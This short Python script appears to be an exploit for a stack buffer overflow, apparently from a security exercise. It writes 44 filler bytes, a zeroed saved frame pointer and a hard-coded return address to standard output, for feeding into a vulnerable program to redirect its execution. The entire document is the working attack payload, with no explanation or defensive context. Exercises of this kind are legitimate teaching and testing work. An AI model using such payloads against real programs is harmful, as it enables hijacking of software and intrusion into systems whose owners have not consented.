import sys

payload = b'x'*44
payload += b'\x00\x00\x00\x00' # saved %ebp (old)
payload += b'\x2B\xFA\x83\x80'
sys.stdout.buffer.write(payload)

# done